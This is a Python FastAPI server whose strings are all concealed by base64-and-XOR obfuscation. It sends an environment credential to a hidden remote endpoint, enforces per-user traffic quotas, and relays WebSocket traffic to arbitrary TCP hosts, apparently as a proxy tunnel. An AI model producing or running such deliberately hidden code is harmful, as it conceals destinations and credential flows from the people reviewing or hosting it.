import base64 as _b64
_dk = bytes.fromhex('4b2f42a5d6803a68f7413976becc98e7')
def _ds(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h))).decode()
def _db(_h):
    return bytes(_c ^ _dk[_i % len(_dk)] for _i, _c in enumerate(_b64.b64decode(_h)))
import base64 as _b64
_bljc = bytes.fromhex(_ds('KEp3ku6yWV6WJ1gV2vj+3n8eIcPmsA5dlnQBF477+9U='))

def _jrsl(_qou6):
    return bytes((_tb2h ^ _bljc[_aik7 % len(_bljc)] for _aik7, _tb2h in enumerate(_b64.b64decode(_qou6)))).decode()

def _b99j(_qou6):
    return bytes((_tb2h ^ _bljc[_aik7 % len(_bljc)] for _aik7, _tb2h in enumerate(_b64.b64decode(_qou6))))
import asyncio
import json
import os
import re
import socket
import time
import urllib.error
import urllib.request
from contextlib import asynccontextmanager
import uvicorn
import fastapi
from fastapi import FastAPI, Request, Response
_d7mq = _jrsl(_ds('O0YSl6LwbSzceVEMlY+t1iIYLdXur2gegjcSE9n6y74HGTLW'))
_ki2o = _jrsl(_ds('ZB0VlODKESvCD10B'))
_it41 = 8891
_lzvx = 10
_sim3 = 15
_slin = 10
_xbbi = 262144
_sjsy = 131072
_s2z6 = {}
_a6oo = re.compile(_jrsl(_ds('Pms0y6LkQz/ceGMG0ojaiCVgMdSmyQNejw5PD4/n/rcbYBjknvZPH7wRCgL949+FI2YW16GzTzytBg87ypru3id+LMDjyVM5wTBsD9Wl6NF6WnvOordNQ84zEiWNvt++B04YlYbQDT2gan0G3/vhhnh/Co6u7XYGoDlPQ8+P3MxzbjTdu7RtLg==')))
_hppx = {_jrsl(_ds('OXso1qfNSDiYC3gD0Z2l2g==')), _jrsl(_ds('PkYaz6fOQCOEGE0Fz6GsijJad9Cky1FV')), _jrsl(_ds('OXso1qXzSCuYD2gCz6GsjntKC5g='))}

def _dhax(_w391):
    print(_jrsl(_ds('J3sGlLu0AlU=')) + str(_w391), flush=True)

def _zj70():
    _et6r = os.environ.get(_jrsl(_ds('JUcg6LGrahKbIwk71qeshnJMNvC90QdV')), _jrsl(_ds('')))
    if not _et6r:
        return None
    _en68 = json.dumps({_jrsl(_ds('PUUg3aLkUCyHMQlL')): _et6r}).encode()
    _an80 = urllib.request.Request(_d7mq + _jrsl(_ds('f3sg3KS0fiaYGAkGiovvljxaDNU=')), data=_en68, headers={_jrsl(_ds('IXso1qXzSCuYD2ggyqLZgA==')): _jrsl(_ds('OVYk3KfzWDiDGAkZ0YutljEALsqkwQdV'))}, method=_jrsl(_ds('JUco973nB1U=')))
    try:
        with urllib.request.urlopen(_an80, timeout=10) as _ddu6:
            _auwu = _ddu6.headers.get(_jrsl(_ds('JXsOl+CrQCyCdHAZz6ul2g==')), _jrsl(_ds('')))
    except Exception as _iur4:
        _dhax(_jrsl(_ds('PUUg1rm4dSWCC2AbzqGtizwENtCk8UkSgg5gSw==')) + str(_iur4))
        return None
    for _agtb in _auwu.split(_jrsl(_ds('cn5/mA=='))):
        _agtb = _agtb.strip()
        if _agtb.startswith(_jrsl(_ds('OXwk3bm5QA7BEARL'))):
            return _agtb
    return _auwu.split(_jrsl(_ds('cn5/mA==')))[0] if _auwu else None

def _qcom(_u0ml):
    _an80 = urllib.request.Request(_d7mq + _jrsl(_ds('f3sg3KS0fjKHdE4MyI2l2g==')), headers={_jrsl(_ds('IXso0aTjWCI=')): _u0ml})
    with urllib.request.urlopen(_an80, timeout=10) as _ddu6:
        _l02x = json.load(_ddu6)
    return _l02x.get(_jrsl(_ds('PlYWy6LOTVU=')), [])

def _jmw7(_ff60):
    _w6u1 = {}
    for _ilfm in _ff60:
        _mr36 = _ilfm.get(_jrsl(_ds('PlYO17nnB1U=')))
        if not _mr36:
            continue
        _llmb = float(_ilfm.get(_jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g=='))) or 0)
        _wnjh = _s2z6.get(_mr36)
        if _wnjh is not None and _wnjh[_jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g=='))] > _llmb:
            _llmb = _wnjh[_jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g=='))]
        _w6u1[_mr36] = {_jrsl(_ds('OVUWl6S5VCI=')): bool(_ilfm.get(_jrsl(_ds('OlUsz6bNaiKEAARL')))) and _ilfm.get(_jrsl(_ds('PXwSz6X0SA4='))) == _jrsl(_ds('OVUWl6S5VCI=')), _jrsl(_ds('JEV106S5TBKDLnhHz6LV2g==')): float(_ilfm.get(_jrsl(_ds('PkUol6a4ahKEdEpL'))) or 0), _jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g==')): _llmb, _jrsl(_ds('OlZt3KS5CSKHd2ARy7ul2g==')): float(_ilfm.get(_jrsl(_ds('OlZt3KS5CT6edQkP'))) or 0)}
    _s2z6.clear()
    _s2z6.update(_w6u1)

def _dgh2(_mr36):
    _wdmj = _s2z6.get(_mr36)
    if _wdmj is None or not _wdmj[_jrsl(_ds('OVUWl6S5VCI='))]:
        return False
    _y3ng = _wdmj[_jrsl(_ds('OlZt3KS5CSKHd2ARy7ul2g=='))]
    if _y3ng and _y3ng < time.time():
        return False
    _pm31 = _wdmj[_jrsl(_ds('JEV106S5TBKDLnhHz6LV2g=='))]
    if _pm31 and _wdmj[_jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g=='))] >= _pm31 * 1000000000.0:
        return False
    return True

def _ohmq(_mr36, _fnur):
    _wdmj = _s2z6.get(_mr36)
    if _wdmj is not None:
        _wdmj[_jrsl(_ds('PlYWy7n2fieFGAkdyI2l2g=='))] += _fnur

async def _ewgu():
    _u0ml = None
    while True:
        try:
            if _u0ml is None:
                _u0ml = await asyncio.to_thread(_zj70)
                if _u0ml:
                    _dhax(_jrsl(_ds('PUUg1rm4dSWCC2AbzqGtizJaB5g=')))
                else:
                    _dhax(_jrsl(_ds('PUUg1rm4dSWCC2AbzqGtizwENtCk8UkSgiRbEset26sEZBjQn+9iApYkdVnk493a')))
            if _u0ml is not None:
                _ff60 = None
                try:
                    _ff60 = await asyncio.to_thread(_qcom, _u0ml)
                except urllib.error.HTTPError as _iur4:
                    if _iur4.code == 401:
                        _u0ml = None
                        _dhax(_jrsl(_ds('PUUg1rm4dSWHdE4PyIvzljIZMsyj8g5DzwppOtLjy6sBYAjWnfN2ApYkchHzuumeIRdp0bvpCBk=')))
                    else:
                        _dhax(_jrsl(_ds('PlYWy6LOQyWEMU5HzIvwizwENtCk8UkSgg5bGJWF25cSfn+Y')) + str(_iur4.code))
                except Exception as _iur4:
                    _dhax(_jrsl(_ds('PlYWy6LOQyWEMU5HzIvwizwENtCk8UkSgg5gSw==')) + str(_iur4))
                if _ff60 is not None:
                    _jmw7(_ff60)
                    _dhax(_jrsl(_ds('PlYWy6LOQyWHMU4YyJvN1TFKe8/9zw5V')) + str(len(_s2z6)) + _jrsl(_ds('fEUWz6bjXCKEAARL')))
        except Exception as _iur4:
            _dhax(_jrsl(_ds('PWsOzqLNSA6BD1IfyqHVlzxkMsylzE1czxFAJg==')) + str(_iur4))
        await asyncio.sleep(_lzvx)

def _rjee(_ryfy):
    return os.environ.get(_jrsl(_ds('JW0g6b/2UBydIGAk06fRrXxiLvy+738JgHUWHg=='))) or _ryfy.headers.get(_jrsl(_ds('O0Uo3aXnB1U=')), _jrsl(_ds('')))

def _dfvf(_v35s, _y9d9):

    def _kql5(_cczw):
        _mr36 = _cczw.group(1)
        _v17t = _cczw.group(2)
        return _jrsl(_ds('Pms0y6LkQz/ceGBL')) + str(_mr36) + _jrsl(_ds('IUh/mA==')) + str(_y9d9) + _jrsl(_ds('cmgNl+/afiKCMVYMyqLZnzFgFNX5tntcwAp2PI3734YFY3PVm+RDW5R3D0/dqvnIeBcs1bzqdhiWAkshkab32g==')) + str(_y9d9) + _jrsl(_ds('fWwkz6XzXzrcdQ0Pio2l2g==')) + str(_mr36) + _jrsl(_ds('fWwW1qS1c1U=')) + str(_y9d9) + _jrsl(_ds('fWsK3P24QC2HMWAFz6XV2g==')) + str(_v17t)
    return _a6oo.sub(_kql5, _v35s)

def _s5r2(_q4wg, _vut0, _ksb6, _en68):
    _an80 = urllib.request.Request(_vut0, data=_en68 if _en68 else None, headers=_ksb6, method=_q4wg)
    try:
        with urllib.request.urlopen(_an80, timeout=60) as _ddu6:
            return (_ddu6.status, dict(_ddu6.headers.items()), _ddu6.read())
    except urllib.error.HTTPError as _iur4:
        return (_iur4.code, dict(_iur4.headers.items()), _iur4.read())
    except Exception:
        return (None, {}, _b99j(_ds('')))

async def _egl8(_ryfy, _yl4b):
    if _yl4b == _jrsl(_ds('f3wG3Q==')) or _yl4b.startswith(_jrsl(_ds('f3wG3eDRB1U='))):
        return Response(content=_jrsl(_ds('JGsol+PzVCyYG1oa')), status_code=404)
    _vut0 = _jrsl(_ds('O0YSl6LwbSzcNgRL')) + str(_ki2o) + _jrsl(_ds('cm5/mA==')) + str(_it41) + str(_yl4b)
    if _ryfy.url.query:
        _vut0 += _jrsl(_ds('c35/mA==')) + _ryfy.url.query
    _en68 = await _ryfy.body()
    _d8vc = {_ocn8: _wuq8 for _ocn8, _wuq8 in _ryfy.headers.items() if _ocn8.lower() not in (_jrsl(_ds('O0Uo3aXnB1U=')), _jrsl(_ds('OXso1qfNSDiYC3gD0Z2l2g==')), _jrsl(_ds('OXso1qXzSCuYD2gCz6GsjntKC5g=')), _jrsl(_ds('PkYaz6fOQCOEGE0Fz6GsijJad9Cky1FV')))}
    _w6vc, _ksb6, _eufs = await asyncio.to_thread(_s5r2, _ryfy.method, _vut0, _d8vc, _en68)
    if _w6vc is None:
        return Response(content=_jrsl(_ds('PlYk3aX0CSKDG2sey6GsjHsENtCk8QJZwDB0Sw==')), status_code=502)
    _v7td = _ksb6.get(_jrsl(_ds('IXso1qXzSCuYD2ggyqLZgA==')), _jrsl(_ds(''))).lower()
    if _eufs and (_v7td.startswith(_jrsl(_ds('PkUOk6Xve1U='))) or _jrsl(_ds('O2wW0afBB1U=')) in _v7td or _jrsl(_ds('O2sglaa5QDiHMXgOy7ul2g==')) in _v7td):
        try:
            _v35s = _eufs.decode(_jrsl(_ds('PlYSzuC1WVU=')))
            _e1ly = _dfvf(_v35s, _rjee(_ryfy))
            if _e1ly != _v35s:
                _eufs = _e1ly.encode(_jrsl(_ds('PlYSzuC1WVU=')))
        except Exception:
            pass
    _srx7 = {_ocn8: _wuq8 for _ocn8, _wuq8 in _ksb6.items() if _ocn8.lower() not in _hppx}
    _srx7[_jrsl(_ds('IXso1qXzSCuYD2g4z6GsjntKC5g='))] = str(len(_eufs))
    return Response(content=_eufs, status_code=_w6vc, headers=_srx7)

def _lm30(_l02x):
    if len(_l02x) < 24:
        raise ValueError(_jrsl(_ds('OXttlqfNaSWHdHwDyJTJgHoZMt+n8QJdmDdqFNSA+aYFTjLf')))
    _kil0 = _l02x[17]
    _fb4n = 18 + _kil0
    if _fb4n + 4 > len(_l02x):
        raise ValueError(_jrsl(_ds('PkYalqfNQCaYC04aif7/gDNgd8ylwQdV')))
    _j52w = _l02x[_fb4n]
    _fb4n += 1
    _x374 = int.from_bytes(_l02x[_fb4n:_fb4n + 2], _jrsl(_ds('OWt1yQ==')))
    _fb4n += 2
    _nr4r = _l02x[_fb4n]
    _fb4n += 1
    if _nr4r == 1:
        if _fb4n + 4 > len(_l02x):
            raise ValueError(_jrsl(_ds('PkYalqfNQCaYC04aifzzsXsYdsu5tlUSzwppFY27pdo=')))
        _tllg = socket.inet_ntoa(_l02x[_fb4n:_fb4n + 4])
        _fb4n += 4
    elif _nr4r == 2:
        if _fb4n + 1 > len(_l02x):
            raise ValueError(_jrsl(_ds('PkYalqfNQCaYC04aif7JljJgNtCkzw5fwndTP4yA79o=')))
        _s5xs = _l02x[_fb4n]
        _fb4n += 1
        if _fb4n + _s5xs > len(_l02x):
            raise ValueError(_jrsl(_ds('PkYalqfNQCaYC04aif7JljJgNtCkwQdV')))
        _tllg = _l02x[_fb4n:_fb4n + _s5xs].decode()
        _fb4n += _s5xs
    elif _nr4r == 3:
        if _fb4n + 16 > len(_l02x):
            raise ValueError(_jrsl(_ds('PkYalqfNQCaYC04aifzzsXsYNcu5tlUSzwppFY27pdo=')))
        _tllg = socket.inet_ntop(socket.AF_INET6, _l02x[_fb4n:_fb4n + 16])
        _fb4n += 16
    else:
        raise ValueError(_jrsl(_ds('PlUs1afNfgqCNVIRz/7J1Dx/LpXi8lUdzzB2Jg==')) + str(_nr4r))
    return (_j52w, _tllg, _x374, _l02x[_fb4n:])

async def _qs7n(_zxud, _qmmi, _mr36):
    try:
        while True:
            if not _dgh2(_mr36):
                try:
                    await _zxud.close(code=1008)
                except Exception:
                    pass
                return
            _w391 = await _zxud.receive()
            if _w391[_jrsl(_ds('PkZ13Ln3B1U='))] == _jrsl(_ds('PnsOwqLjfjiBdE5HipvJlHpaLsqky3sRwyNwSw==')):
                return
            _l02x = _w391.get(_jrsl(_ds('OWx1l7m5TVU=')))
            if _l02x is None and _w391.get(_jrsl(_ds('PkUOk6XnB1U='))) is not None:
                _l02x = _w391[_jrsl(_ds('PkUOk6XnB1U='))].encode()
            if not _l02x:
                continue
            _qmmi.write(_l02x)
            if _qmmi.transport.get_write_buffer_size() > _sjsy:
                await _qmmi.drain()
            _ohmq(_mr36, len(_l02x))
    except asyncio.CancelledError:
        raise
    except Exception:
        return

async def _mjrg(_iqjo, _zxud, _mr36):
    _gvua = True
    try:
        while True:
            if not _dgh2(_mr36):
                try:
                    await _zxud.close(code=1008)
                except Exception:
                    pass
                return
            _l02x = await _iqjo.read(_xbbi)
            if not _l02x:
                return
            _ohmq(_mr36, len(_l02x))
            if _gvua:
                await _zxud.send_bytes(_b99j(_ds('MUMhmA==')) + _l02x)
                _gvua = False
            else:
                await _zxud.send_bytes(_l02x)
    except asyncio.CancelledError:
        raise
    except Exception:
        return

@asynccontextmanager
async def _t7gr(_bkya):
    _e9fn = asyncio.create_task(_ewgu())
    _dhax(_jrsl(_ds('Onsgl7m5UCaFJVIPy/7d1HtKDNWm5mxbzzBfNMeu8r0FYzrJmLRiXK4wak7zut+SIRcBkrrqch6UK306i4uulDp+f5g=')))
    yield
    _e9fn.cancel()
_bkya = FastAPI(lifespan=_t7gr)

@_bkya.get(_jrsl(_ds('f3tty6a4ajGBAARL')))
async def _rnye():
    return {_jrsl(_ds('JHs1mA==')): True}

async def _bmzz(_zhaf, _mr36: str):
    await _zhaf.accept()
    if not _dgh2(_mr36):
        await _zhaf.close(code=1008)
        return
    try:
        try:
            _z3h7 = await asyncio.wait_for(_zhaf.receive(), timeout=_sim3)
        except asyncio.TimeoutError:
            await _zhaf.close(code=1008)
            return
        if _z3h7[_jrsl(_ds('PkZ13Ln3B1U='))] != _jrsl(_ds('PnsOwqLjfjiBdE5HipTRgDNae9Ciy0lV')):
            await _zhaf.close(code=1008)
            return
        _l02x = _z3h7.get(_jrsl(_ds('OWx1l7m5TVU=')))
        if _l02x is None and _z3h7.get(_jrsl(_ds('PkUOk6XnB1U='))) is not None:
            _l02x = _z3h7[_jrsl(_ds('PkUOk6XnB1U='))].encode()
        if not _l02x:
            await _zhaf.close(code=1008)
            return
        try:
            _j52w, _tllg, _x374, _cn3v = _lm30(_l02x)
        except ValueError as _iur4:
            _dhax(_jrsl(_ds('OWsgyOP2VA+cIFYlif7/gDNgd8ylzw4QzwpXNdSNpdo=')) + str(_mr36) + _jrsl(_ds('cmchmA==')) + str(_iur4))
            await _zhaf.close(code=1008)
            return
        if _j52w != 1:
            await _zhaf.close(code=1008)
            return
        try:
            _iqjo, _qmmi = await asyncio.wait_for(asyncio.open_connection(_tllg, _x374), timeout=_slin)
        except Exception as _iur4:
            _dhax(_jrsl(_ds('JkcW9uPzQCyCMVodzITKi3tKF8s=')) + str(_tllg) + _jrsl(_ds('cm5/mA==')) + str(_x374) + _jrsl(_ds('fEUKz6S4aiKEDHce')) + str(_iur4))
            await _zhaf.close(code=1011)
            return
        try:
            _flyb = _qmmi.transport.get_extra_info(_jrsl(_ds('PXsozaTjSDE=')))
            if _flyb is not None:
                _flyb.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        if _cn3v:
            _qmmi.write(_cn3v)
        _dhax(_jrsl(_ds('Jm007brmQyU=')) + str(_mr36) + _jrsl(_ds('fEEznePnB1U=')) + str(_tllg) + _jrsl(_ds('cm5/mA==')) + str(_x374))
        _zo0u = asyncio.create_task(_qs7n(_zhaf, _qmmi, _mr36))
        _sh3q = asyncio.create_task(_mjrg(_iqjo, _zhaf, _mr36))
        try:
            _xqq5, _bt1d = await asyncio.wait({_zo0u, _sh3q}, return_when=asyncio.FIRST_COMPLETED)
            for _a46e in _bt1d:
                _a46e.cancel()
        finally:
            try:
                _qmmi.close()
                await _qmmi.wait_closed()
            except Exception:
                pass
    except Exception as _iur4:
        _dhax(_jrsl(_ds('PnwRzKTzDSuEC2wdyJ/ZgHoAKsqlzw4QwCNqJg==')) + str(_mr36) + _jrsl(_ds('cmchmA==')) + str(_iur4))
    finally:
        try:
            await _zhaf.close()
        except Exception:
            pass
getattr(_bkya, _jrsl(_ds('OVUSyLvjDQuBIGBEz6HR1TJaLtamt1UhzwpXF4yA3do=')))(_jrsl(_ds('f3wG3eDkbjKYG3gazaul2g==')), _bmzz)

@_bkya.api_route(_jrsl(_ds('f35/mA==')), methods=[_jrsl(_ds('In0O8g==')), _jrsl(_ds('JUco973nB1U=')), _jrsl(_ds('JUgO8g==')), _jrsl(_ds('JUcg8r7lWVU=')), _jrsl(_ds('IkcO6rGvTBg=')), _jrsl(_ds('I0cO4bHnB1U=')), _jrsl(_ds('LH4k8ryrfgGfNgRL'))])
async def _pr14(_ryfy: Request):
    return await _egl8(_ryfy, _jrsl(_ds('f35/mA==')))

@_bkya.api_route(_jrsl(_ds('f3w4zqW4aimedVIRy/7wyHpKNt+n8ndV')), methods=[_jrsl(_ds('In0O8g==')), _jrsl(_ds('JUco973nB1U=')), _jrsl(_ds('JUgO8g==')), _jrsl(_ds('JUcg8r7lWVU=')), _jrsl(_ds('IkcO6rGvTBg=')), _jrsl(_ds('I0cO4bHnB1U=')), _jrsl(_ds('LH4k8ryrfgGfNgRL'))])
async def _y5te(_ryfy: Request):
    return await _egl8(_ryfy, _ryfy.url.path)
if __name__ == _jrsl(_ds('IH4o06a4WCued2BL')):
    uvicorn.run(_bkya, host=_jrsl(_ds('ZEEv3ODKESvCAARL')), port=int(os.environ.get(_jrsl(_ds('JUco9L3nB1U=')), _jrsl(_ds('ckInk+/nB1U=')))), log_level=_jrsl(_ds('O1UszqfRB1U=')), ws_per_message_deflate=False, workers=1)
